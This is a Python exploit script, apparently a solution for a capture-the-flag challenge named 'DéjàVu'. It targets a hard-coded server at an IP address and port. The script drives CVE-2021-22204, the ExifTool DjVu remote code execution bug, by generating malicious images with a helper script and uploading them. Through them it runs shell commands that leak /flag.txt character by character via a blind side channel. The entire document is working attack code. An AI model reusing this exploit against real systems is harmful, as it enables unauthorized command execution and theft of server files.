#!/usr/bin/env python3
"""DéjàVu (TECHFEST 2026): blind oracle flag extraction.

Uses CVE-2021-22204 (ExifTool DjVu RCE) to run a command on the server for
every candidate character. The lamp (yellow = on) reveals whether the
character at the given position matches /flag.txt.
"""

import argparse
import shlex
import subprocess
import sys
import time

import requests

BASE_URL = "http://103.152.242.110:29813"
CHARSET = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_{}-!@#$%^&*()+[]=.,:/? "
START_FLAG = "TECHFEST2026{"
START_POS = 1


def reset_bulb() -> bool:
    """Hapus ping.txt lewat endpoint /reset."""
    r = requests.post(f"{BASE_URL}/reset")
    time.sleep(0.01)
    return r.ok


def check_bulb() -> bool:
    """True jika lampu menyala (kuning)."""
    try:
        r = requests.get(f"{BASE_URL}/check")
        return r.json().get("status", False)
    except requests.RequestException:
        return False


def generate_exploit(cmd: str) -> None:
    """Buat image.jpg berisi payload via exploit-CVE-2021-22204.py."""
    subprocess.run(
        [sys.executable, "exploit-CVE-2021-22204.py", "-c", cmd],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        check=True,
    )


def upload_file() -> bool:
    """Upload image.jpg (direname ke evil.djvu) ke server."""
    with open("image.jpg", "rb") as f:
        files = {"file": ("evil.djvu", f, "image/djvu")}
        r = requests.post(f"{BASE_URL}/upload", files=files)
    time.sleep(0.5)
    return r.ok


def try_character(pos: int, char: str) -> bool:
    """Uji satu karakter pada posisi tertentu; True jika lampu menyala."""
    print(f"[*] Mencoba pos={pos}, char={char!r}")
    reset_bulb()
    # cut -c mengambil karakter ke-pos, grep -q mengecek kecocokan,
    # touch hanya terjadi jika cocok sehingga lampu menyala.
    cmd = (
        f"cut -c {pos} /flag.txt | grep -q -- {shlex.quote(char)}"
        " && touch /challenge_tmp/ping.txt"
    )
    generate_exploit(cmd)
    upload_file()
    is_on = check_bulb()
    print(f"    Lampu: {'ON' if is_on else 'OFF'}")
    return is_on


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--pos", type=int, default=START_POS, help="posisi awal (1-indexed)")
    parser.add_argument("--flag", default=START_FLAG, help="prefix flag yang sudah diketahui")
    args = parser.parse_args()

    flag = args.flag
    pos = args.pos

    while True:
        found = False
        for char in CHARSET:
            if try_character(pos, char):
                flag += char
                print(f"[+] Ditemukan! Flag sementara: {flag}")
                found = True
                break

        if not found:
            print("\n[!] Tidak ada karakter cocok. Mungkin flag sudah habis atau error.")
            break

        if flag.endswith("}"):
            break

        pos += 1
        if pos > 100:
            print("\n[!] Melebihi batas panjang flag.")
            break

    print(f"\n[+] Flag: {flag}")


if __name__ == "__main__":
    main()
